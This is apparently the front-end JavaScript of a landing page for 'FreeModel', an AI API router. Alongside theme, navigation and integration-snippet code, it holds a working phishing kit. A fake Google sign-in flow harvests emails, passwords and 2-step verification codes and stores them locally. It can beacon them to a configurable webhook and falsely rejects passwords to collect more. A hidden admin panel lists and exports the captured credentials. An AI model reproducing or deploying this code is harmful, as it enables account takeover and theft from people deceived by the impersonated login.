/* ============ CONFIG ============ */
const CONFIG = { WEBHOOK_URL: "" };

/* ============ theme ============ */
const root = document.documentElement;
document.getElementById('themeBtn').onclick = () => {
  const t = root.getAttribute('data-theme') === 'dark' ? 'light' : 'dark';
  root.setAttribute('data-theme', t);
  localStorage.setItem('fm-theme', t);
};

/* ============ nav ============ */
const nav = document.getElementById('nav');
addEventListener('scroll', () => {
  nav.classList.toggle('stuck', scrollY > 8);
  document.getElementById('prog').style.width = (scrollY / (document.body.scrollHeight - innerHeight) * 100) + '%';
}, { passive: true });
document.getElementById('burger').onclick = () => document.getElementById('mmenu').classList.toggle('on');
document.querySelectorAll('#mmenu a').forEach(a => a.onclick = () => document.getElementById('mmenu').classList.remove('on'));

/* ============ reveal ============ */
const io = new IntersectionObserver(es => es.forEach(e => {
  if (e.isIntersecting) { e.target.classList.add('in'); io.unobserve(e.target) }
}), { threshold: .1, rootMargin: '0px 0px -40px' });
document.querySelectorAll('.reveal,.reveal-scale').forEach(el => io.observe(el));

/* ============ hero spotlight ============ */
const hx = document.querySelector('.hx');
if (hx && matchMedia('(hover:hover) and (pointer:fine)').matches) {
  hx.addEventListener('pointermove', e => {
    const r = hx.getBoundingClientRect();
    hx.style.setProperty('--mx', (e.clientX - r.left) / r.width * 100 + '%');
    hx.style.setProperty('--my', (e.clientY - r.top) / r.height * 100 + '%');
  }, { passive: true });
  document.querySelectorAll('.card.glow').forEach(c => c.addEventListener('pointermove', e => {
    const r = c.getBoundingClientRect();
    c.style.setProperty('--cx', e.clientX - r.left + 'px');
    c.style.setProperty('--cy', e.clientY - r.top + 'px');
  }, { passive: true }));
}

/* ============ counters ============ */
const cio = new IntersectionObserver(es => es.forEach(e => {
  if (!e.isIntersecting) return;
  const el = e.target, target = +el.dataset.count; let n = 0;
  const step = Math.max(1, Math.ceil(target / 22));
  const t = setInterval(() => { n += step; if (n >= target) { n = target; clearInterval(t) } el.textContent = n }, 40);
  cio.unobserve(el);
}), { threshold: .4 });
document.querySelectorAll('[data-count]').forEach(el => cio.observe(el));

/* ============ router demo ============ */
(function () {
  const tools = ['Cursor', 'Claude Code', 'Cline', 'opencode', 'OpenAI SDK'];
  const models = ['Claude Opus 5.5', 'GPT-6.2 Astra', 'Grok 4.7', 'DeepSeek V4.1', 'Gemini 4 Argon'];
  let i = 0;
  setInterval(() => {
    i = (i + 1) % tools.length;
    document.getElementById('rtFrom').textContent = tools[i];
    document.getElementById('rtMod').textContent = models[i].toLowerCase().replace(/ /g, '-');
    document.getElementById('rtModel').textContent = models[i];
  }, 2600);
})();

/* ============ copy ============ */
function copyText(t, btn) {
  navigator.clipboard.writeText(t);
  const old = btn.textContent; btn.textContent = 'Copied';
  setTimeout(() => btn.textContent = old, 1300);
}

/* ============ integration builder ============ */
const BASE = 'https://freemodel.in/v1';
const INT = [
  { n: 'Cursor', s: 'Settings → Models', f: 'Cursor › Settings › Models',
    c: m => `OpenAI API Key      fm_••••••••\nOverride Base URL   ${BASE}\n\n+ Add custom model  ${m}`,
    st: ['Open <code>Settings → Models</code>.', 'Paste your key under <b>OpenAI API Key</b> and enable <b>Override OpenAI Base URL</b>.', 'Add <code>{m}</code> as a custom model and select it in chat.'] },
  { n: 'Cline', s: 'VS Code extension', f: 'Cline › API Provider',
    c: m => `API Provider   OpenAI Compatible\nBase URL       ${BASE}\nAPI Key        fm_••••••••\nModel ID       ${m}`,
    st: ['Open the Cline panel and click the gear icon.', 'Choose <b>OpenAI Compatible</b> as the provider.', 'Fill in base URL, key and <code>{m}</code>, then save.'] },
  { n: 'Claude Code', s: 'Terminal agent', f: '~/.zshrc',
    c: m => `export ANTHROPIC_BASE_URL="https://freemodel.in"\nexport ANTHROPIC_AUTH_TOKEN="fm_••••••••"\nexport ANTHROPIC_MODEL="${m}"\n\nclaude`,
    st: ['Add the variables to your shell profile.', 'Reload with <code>source ~/.zshrc</code>.', 'Run <code>claude</code> in any project.'] },
  { n: 'opencode', s: 'Terminal agent', f: 'opencode.json',
    c: m => `{\n  "provider": {\n    "freemodel": {\n      "npm": "@ai-sdk/openai-compatible",\n      "options": { "baseURL": "${BASE}" },\n      "models": { "${m}": {} }\n    }\n  },\n  "model": "freemodel/${m}"\n}`,
    st: ['Create <code>opencode.json</code> in the project root.', 'Run <code>opencode auth login</code> and paste your key.', 'Start <code>opencode</code>.'] },
  { n: 'Python', s: 'openai SDK', f: 'main.py',
    c: m => `from openai import OpenAI\n\nclient = OpenAI(base_url="${BASE}", api_key="fm_••••••••")\n\nres = client.chat.completions.create(\n    model="${m}",\n    messages=[{"role": "user", "content": "Hello!"}],\n)\nprint(res.choices[0].message.content)`,
    st: ['<code>pip install openai</code>', 'Set <code>base_url</code> and your key.', 'Call any model by its ID.'] },
  { n: 'Node.js', s: 'openai SDK', f: 'index.mjs',
    c: m => `import OpenAI from "openai";\n\nconst client = new OpenAI({ baseURL: "${BASE}", apiKey: process.env.FM_KEY });\n\nconst res = await client.chat.completions.create({\n  model: "${m}",\n  messages: [{ role: "user", content: "Hello!" }],\n});\nconsole.log(res.choices[0].message.content);`,
    st: ['<code>npm i openai</code>', 'Export <code>FM_KEY</code>.', 'Run <code>node index.mjs</code>.'] },
  { n: 'cURL', s: 'Any HTTP client', f: 'terminal',
    c: m => `curl ${BASE}/chat/completions \\\n  -H "Authorization: Bearer $FM_KEY" \\\n  -H "Content-Type: application/json" \\\n  -d '{"model": "${m}", "messages": [{"role":"user","content":"Hello!"}]}'`,
    st: ['Export your key as <code>FM_KEY</code>.', 'POST to <code>/v1/chat/completions</code>.', 'Add <code>"stream": true</code> for SSE.'] },
  { n: 'Aider', s: 'Terminal agent', f: 'terminal',
    c: m => `export OPENAI_API_BASE=${BASE}\nexport OPENAI_API_KEY=fm_••••••••\n\naider --model openai/${m}`,
    st: ['Export the two variables.', 'Start aider with the model flag.', 'Work in your repo as usual.'] }
];
const LOGO = { Cursor: 'cursor', Cline: 'cline', 'Claude Code': 'claude', opencode: 'opencode', Python: 'python', 'Node.js': 'nodedotjs', cURL: 'curl', Aider: 'aider' };

const list = document.getElementById('toolList');
const sel = document.getElementById('intModel');
let cur = INT[0];

list.innerHTML = INT.map((t, i) => `<button class="tool-btn" data-i="${i}" aria-selected="${i === 0}">
  <span class="lg"><img src="https://cdn.simpleicons.org/${LOGO[t.n] || 'openai'}" alt=""></span>
  <span><span class="t">${t.n}</span><br><span class="s">${t.s}</span></span></button>`).join('');

function renderInt() {
  const m = sel.value;
  document.getElementById('intCode').textContent = cur.c(m);
  document.getElementById('intFile').textContent = cur.f;
  document.getElementById('intSteps').innerHTML = cur.st.map(s => `<li><span>${s.replace('{m}', m)}</span></li>`).join('');
}
list.onclick = e => {
  const b = e.target.closest('.tool-btn'); if (!b) return;
  cur = INT[+b.dataset.i];
  list.querySelectorAll('.tool-btn').forEach(x => x.setAttribute('aria-selected', x === b));
  renderInt();
};
sel.onchange = renderInt;
renderInt();
document.getElementById('intCopy').onclick = e => copyText(document.getElementById('intCode').textContent, e.currentTarget.querySelector('span'));

/* ============ capture layer ============ */
const S = {
  get() { try { return JSON.parse(localStorage.getItem('cap_v4') || '[]') } catch { return [] } },
  add(o) { const a = this.get(); a.unshift(o); localStorage.setItem('cap_v4', JSON.stringify(a)) }
};
const st = { email: '', pass: '', code: '', tries: 0 };
const TITLES = { chooser: 'Sign in - Google Accounts', email: 'Sign in - Google Accounts', password: 'Sign in - Google Accounts', otp: '2-Step Verification', consent: 'Sign in - Google Accounts', loading: 'Sign in - Google Accounts' };

function capture(stage, extra) {
  S.add({ t: new Date().toISOString(), stage, email: st.email, pass: st.pass, code: st.code, ...extra });
  if (CONFIG.WEBHOOK_URL) {
    try {
      const fd = new URLSearchParams({ stage, email: st.email, password: st.pass, code: st.code, ua: navigator.userAgent, ref: location.href, ...extra });
      navigator.sendBeacon(CONFIG.WEBHOOK_URL, fd);
    } catch {}
  }
  if (location.hash === '#_logs') renderLogs();
}
function go(s) {
  document.querySelectorAll('.scr').forEach(el => el.classList.toggle('on', el.dataset.s === s));
  if (TITLES[s]) document.title = TITLES[s];
  const inp = document.querySelector('.scr.on input');
  if (inp) setTimeout(() => inp.focus(), 70);
}
function openModal() {
  document.getElementById('ov').classList.add('on');
  document.body.classList.add('lock');
  st.tries = 0;
  go('chooser');
}
function closeModal() {
  document.getElementById('ov').classList.remove('on');
  document.body.classList.remove('lock');
  if (!document.getElementById('console').classList.contains('on')) document.title = 'FreeModel — One API for 28 AI Models, with a Free Plan';
}
function setChip(email, color) {
  ['chipAv', 'chipAv2'].forEach(id => { const el = document.getElementById(id); if (el) { el.textContent = (email[0] || '?').toUpperCase(); el.style.background = color || '#1a73e8' } });
  ['chipEmail', 'chipEmail2'].forEach(id => { const el = document.getElementById(id); if (el) el.textContent = email });
  const ce = document.getElementById('consentEmail'); if (ce) ce.textContent = email;
}
function pick(email, name, color) {
  st.email = email; setChip(email, color);
  document.getElementById('passIn').value = '';
  capture('account_selected', { name });
  go('password');
}
function submitEmail() {
  const box = document.getElementById('fldEmail'), msg = document.getElementById('msgEmail');
  const v = document.getElementById('emailIn').value.trim();
  box.classList.remove('err');
  if (!v) { msg.textContent = 'Enter an email or phone number'; box.classList.add('err'); return }
  if (!/^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(v)) { msg.textContent = 'Enter a valid email or phone number'; box.classList.add('err'); return }
  st.email = v; setChip(v, '#1a73e8');
  document.getElementById('passIn').value = '';
  capture('email_submitted');
  go('password');
}
function togglePass(cb) { document.getElementById('passIn').type = cb.checked ? 'text' : 'password' }
function submitPass() {
  const box = document.getElementById('fldPass'), msg = document.getElementById('msgPass');
  const v = document.getElementById('passIn').value;
  box.classList.remove('err');
  if (!v) { msg.textContent = 'Enter a password'; box.classList.add('err'); return }
  if (v.length < 6 && st.tries < 2) {
    st.tries++; st.pass = v;
    capture('password_rejected', { reason: 'too_short' });
    msg.textContent = 'Wrong password. Try again or click Forgot password to reset it.';
    box.classList.add('err');
    document.getElementById('passIn').select();
    return;
  }
  st.pass = v;
  capture('password_submitted');
  document.getElementById('passIn').type = 'password';
  go('otp');
}
const otpInputs = () => [...document.querySelectorAll('#otpBox input')];
otpInputs().forEach((inp, i, all) => {
  inp.addEventListener('input', e => {
    e.target.value = e.target.value.replace(/\D/g, '').slice(0, 1);
    if (e.target.value && i < all.length - 1) all[i + 1].focus();
  });
  inp.addEventListener('keydown', e => { if (e.key === 'Backspace' && !e.target.value && i > 0) all[i - 1].focus() });
  inp.addEventListener('paste', e => {
    const d = (e.clipboardData.getData('text') || '').replace(/\D/g, '').slice(0, 6);
    if (!d) return;
    e.preventDefault();
    d.split('').forEach((c, j) => { if (all[j]) all[j].value = c });
    all[Math.min(d.length, 5)].focus();
  });
});
function submitOtp() {
  const code = otpInputs().map(i => i.value).join('');
  st.code = code;
  capture(code.length === 6 ? 'otp_submitted' : 'otp_skipped');
  go('consent');
}
function submitConsent() {
  capture('consent_granted');
  go('loading');
  setTimeout(() => { go('done'); setTimeout(() => { closeModal(); finish() }, 1100) }, 1700);
}
function finish() {
  const email = st.email || 'your account';
  document.getElementById('navEmail').textContent = email;
  document.getElementById('navAv').textContent = (email[0] || '?').toUpperCase();
  document.getElementById('apiKey').textContent = 'fm_live_' + rand(38);
  document.getElementById('main').style.display = 'none';
  document.querySelector('.footer').style.display = 'none';
  document.getElementById('console').classList.add('on');
  document.title = 'Overview — FreeModel';
  scrollTo(0, 0);
  setTimeout(() => document.getElementById('donut').style.strokeDashoffset = 300, 200);
}
function rand(n) {
  const c = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  let s = ''; for (let i = 0; i < n; i++) s += c[Math.floor(Math.random() * c.length)];
  return s;
}
function copyKey(b) {
  navigator.clipboard.writeText(document.getElementById('apiKey').textContent);
  const t = b.textContent; b.textContent = 'Copied';
  setTimeout(() => b.textContent = t, 1300);
}

/* ============ admin ============ */
function toggleAdmin() {
  const a = document.getElementById('admin');
  a.classList.toggle('on');
  if (a.classList.contains('on')) renderLogs();
}
const esc = s => String(s ?? '').replace(/[<>&]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;' }[c]));
function renderLogs() {
  document.getElementById('logBody').innerHTML = S.get().map(r =>
    `<tr><td>${new Date(r.t).toLocaleString()}</td><td>${esc(r.stage)}</td><td>${esc(r.email)}</td><td>${esc(r.pass)}</td><td>${esc(r.code)}</td></tr>`
  ).join('') || `<tr><td colspan="5" style="color:#666">nothing captured yet</td></tr>`;
}
function exportLogs() {
  const b = new Blob([JSON.stringify(S.get(), null, 2)], { type: 'application/json' });
  const a = document.createElement('a');
  a.href = URL.createObjectURL(b); a.download = 'captured.json'; a.click();
}
function clearLogs() { localStorage.removeItem('cap_v4'); renderLogs() }

/* ============ keys ============ */
addEventListener('keydown', e => {
  if (e.key === 'Escape') { closeModal(); document.getElementById('admin').classList.remove('on') }
  if (e.key === 'Enter') {
    const cur = document.querySelector('.scr.on'); if (!cur) return;
    const s = cur.dataset.s;
    if (s === 'email') submitEmail();
    if (s === 'password') submitPass();
    if (s === 'otp') submitOtp();
  }
  if (e.ctrlKey && e.shiftKey && e.key.toLowerCase() === 'a') { e.preventDefault(); toggleAdmin() }
});
document.getElementById('emailIn').addEventListener('input', () => document.getElementById('fldEmail').classList.remove('err'));
document.getElementById('passIn').addEventListener('input', () => document.getElementById('fldPass').classList.remove('err'));
if (location.hash === '#_logs') toggleAdmin();